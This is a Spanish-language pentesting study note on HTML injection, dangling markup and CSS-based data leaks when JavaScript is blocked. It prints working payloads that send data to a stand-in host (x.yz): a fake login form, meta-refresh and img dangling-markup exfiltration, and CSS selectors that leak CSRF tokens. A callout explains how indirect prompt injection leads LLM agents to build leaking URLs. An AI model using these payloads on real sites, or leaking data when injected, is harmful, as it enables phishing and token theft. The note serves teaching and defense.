---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Qué se puede hacer con inyección de HTML cuando no hay forma de ejecutar JavaScript: phishing in-domain, exfiltración por markup colgante y fuga de datos vía CSS"
Fecha de actualización: 2026-12-11
Nota previa: "[[10 - XSS en frameworks modernos]]"
Nota siguiente: "[[12 - XSS vía postMessage]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
<mark style="background: #ADCCFFA6;">La *HTML injection* y el *content spoofing* inyectan contenido en el HTML de la página **sin ejecutar JavaScript**</mark> — el primo "sin JS" del [[00 - Introducción a XSS|XSS]]. En aislado tienen impacto bajo, pero una de sus técnicas —el *dangling markup*— escala a **exfiltración de datos** precisamente cuando el XSS está bloqueado, y ahí está su valor en el arsenal avanzado.

# Las tres gradaciones

| Clase | Qué consigues inyectar | Impacto típico |
| - | - | - |
| **Content spoofing** | Solo texto plano (las etiquetas se escapan) | Social engineering puro; muchos programas lo cierran `N/A` |
| **HTML injection** | Etiquetas, sin scripts ni `on*` | <mark style="background: #FFB86CA6;">Phishing *in-domain*, defacing, exfiltración por markup</mark> |
| **XSS** | JavaScript | Todo lo anterior y más |

La frontera entre las dos primeras determina si tienes algo que reportar, así que conviene medirla con el canario de caracteres de [[05 - Descubrimiento de XSS|descubrimiento]], no a ojo.

## HTML injection: el formulario falso

Sin JavaScript sigues pudiendo colar un `<form>` que apunte a tu servidor:

```html
<form method="POST" action="https://x.yz/capture">
  <input name="username" autocomplete="username">
  <input type="password" name="password" autocomplete="current-password">
  <input type="submit" value="Log in">
</form>
```

Es el ataque de [[10 - Phishing|phishing in-domain]] completo, sin una línea de JS: el dominio, el TLS y la ruta son auténticos. Y la mitigación es una directiva que casi nadie pone: <mark style="background: #FF5582A6;">`form-action 'self'`</mark>.

Un detalle de parser que amplía el vector: si tu inyección cae **dentro** de un formulario existente, no necesitas crear uno — HTML no permite formularios anidados, así que el `<form>` interior se descarta, pero un `<input>` o un `<button formaction="https://x.yz/">` tuyo pasa a formar parte del formulario legítimo y **cambia su destino**.

# Bypass por codificación de caracteres

Un filtro que quita `<` y `>` pero **decodifica entidades después** de filtrar cae con la entrada codificada:

```text
&#60;h1&#62;texto&#60;/h1&#62;   →   <h1>texto</h1>
```

<mark style="background: #FF5582A6;">Regla: prueba siempre plano **y** codificado</mark> (entidades decimales y hex, URL-encoding, doble codificación). Es el caso Coinbase (200 $): filtraban etiquetas pero decodificaban entidades, y con valores HTML-encoded se renderizó un `<form>` de credenciales. [CyberChef](https://gchq.github.io/CyberChef/) genera las variantes de una vez.

# Dangling markup: el mecanismo

La técnica que convierte una inyección de HTML "inofensiva" en robo de datos. <mark style="background: #ADCCFFA6;">Se inyecta una etiqueta con un atributo cuya comilla **no se cierra**</mark>; el tokenizador queda en estado de valor de atributo entrecomillado y sigue consumiendo todo el documento como parte de ese valor **hasta encontrar la siguiente comilla del mismo tipo**.

```html
<meta http-equiv="refresh" content="0; url=https://x.yz/log?d=
```

Todo lo que haya entre esa comilla y la próxima del documento —un token CSRF en un campo oculto, un email, un nombre— viaja como parámetro en la navegación a tu servidor. Variantes por si el `<meta>` está filtrado:

```html
<img src="https://x.yz/log?d=
<link rel=stylesheet href="https://x.yz/log?d=
<table background="https://x.yz/log?d=
<textarea>            <!-- no exfiltra, pero "come" el resto de la página: defacing -->
```

Es exactamente el caso HackerOne (500 $, Inti De Ceukelaire): un editor Markdown mal configurado permitía una comilla colgante en un `<meta>`, sobre la exfiltración vía `meta` refresh que documentó filedescriptor.

> [!warning]+ Qué lo frena hoy, y qué no
> El dangling markup ha perdido fuelle pero **no está muerto**, y la distinción es la que decide si pierdes el tiempo:
> - Una [[04 - Content Security Policy (CSP)|CSP]] estricta corta los vectores que **cargan un recurso**: `img-src`, `style-src` y `connect-src` frenan `<img>`, la hoja de estilo y el `fetch`.
> - Los navegadores modernos bloquean parte de ellos por su cuenta, y Chrome restringe caracteres sin codificar en las URLs que construye así.
> - <mark style="background: #FFB86CA6;">La exfiltración por **navegación** (`<meta http-equiv=refresh>`) no la frena ninguna directiva de forma fiable</mark>, porque `navigate-to` se retiró de la especificación de CSP. Ese es el sink que sobrevive, junto con las políticas a las que les falta `form-action` o `base-uri`.
>
> Fuente: [PortSwigger — Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup).

# Exfiltrar con CSS, cuando solo te dejan estilos

El caso extremo: el sanitizador permite `<style>` o atributos `style` pero nada más. <mark style="background: #8000E1A6;">Los selectores de atributo de CSS son un oráculo carácter a carácter</mark>, porque cada regla que casa provoca una petición:

```html
<style>
input[name=csrf][value^="a"] { background: url(https://x.yz/?a) }
input[name=csrf][value^="b"] { background: url(https://x.yz/?b) }
/* ... una regla por carácter, y se repite con el prefijo ya conocido */
</style>
```

Cada ronda revela un carácter del token. Es lento y necesita que la víctima permanezca en la página —o varias cargas—, pero funciona sin una línea de JavaScript y sirve también para robar un **nonce de CSP** ([[05 - Bypass de CSP]]). Lo cortan `style-src` restrictivo y, para el nonce concretamente, que Chrome lo oculte del DOM.

> [!info]+ La misma primitiva, actor nuevo
> Los ataques de exfiltración contra agentes LLM de 2025-2026 son dangling markup con otro autor de la etiqueta. En [[06 - EchoLeak y la exfiltración zero-click|EchoLeak (CVE-2025-32711)]], `ForcedLeak` y `CamoLeak`, quien construye la URL con los datos dentro **es el propio modelo**, inducido por [[05 - Inyección indirecta en RAG, email y web|prompt injection indirecta]]. El sink es idéntico —un recurso remoto que el cliente carga solo— y la defensa también: no renderizar recursos externos cuya URL contenga datos variables.

# Cazarlo y defender

Al [[05 - Descubrimiento de XSS|descubrir XSS]], vigila los parámetros reflejados en el HTML **aunque no ejecuten JavaScript**. Si `?error=access_denied` se pinta en la página —caso Within Security, 250 $: un parámetro `error` de WordPress mostraba texto arbitrario sobre el login— tienes al menos content spoofing y quizá dangling markup.

Defensa, por orden de eficacia:

1. Escapar o sanear todo HTML de usuario.
2. <mark style="background: #FF5582A6;">Servir el token CSRF en una **cabecera**, no en un campo oculto del formulario</mark>: así un markup colgante no tiene nada que capturar. Es la mitigación específica de esta técnica y casi nunca se aplica por este motivo.
3. CSP con `form-action 'self'`, `base-uri 'none'`, `img-src` y `style-src` restringidos.

Los dos vectores que cierran el sub-tema atacan superficies que ni el sanitizador ni la CSP cubren: la mensajería entre ventanas y los trabajadores de servicio. Primero, [[12 - XSS vía postMessage]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup)
> - [WHATWG HTML — attribute value (double-quoted) state](https://html.spec.whatwg.org/multipage/parsing.html#attribute-value-(double-quoted)-state) — por qué el atributo "engulle" el documento.
> - [MDN — `form-action`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/form-action)
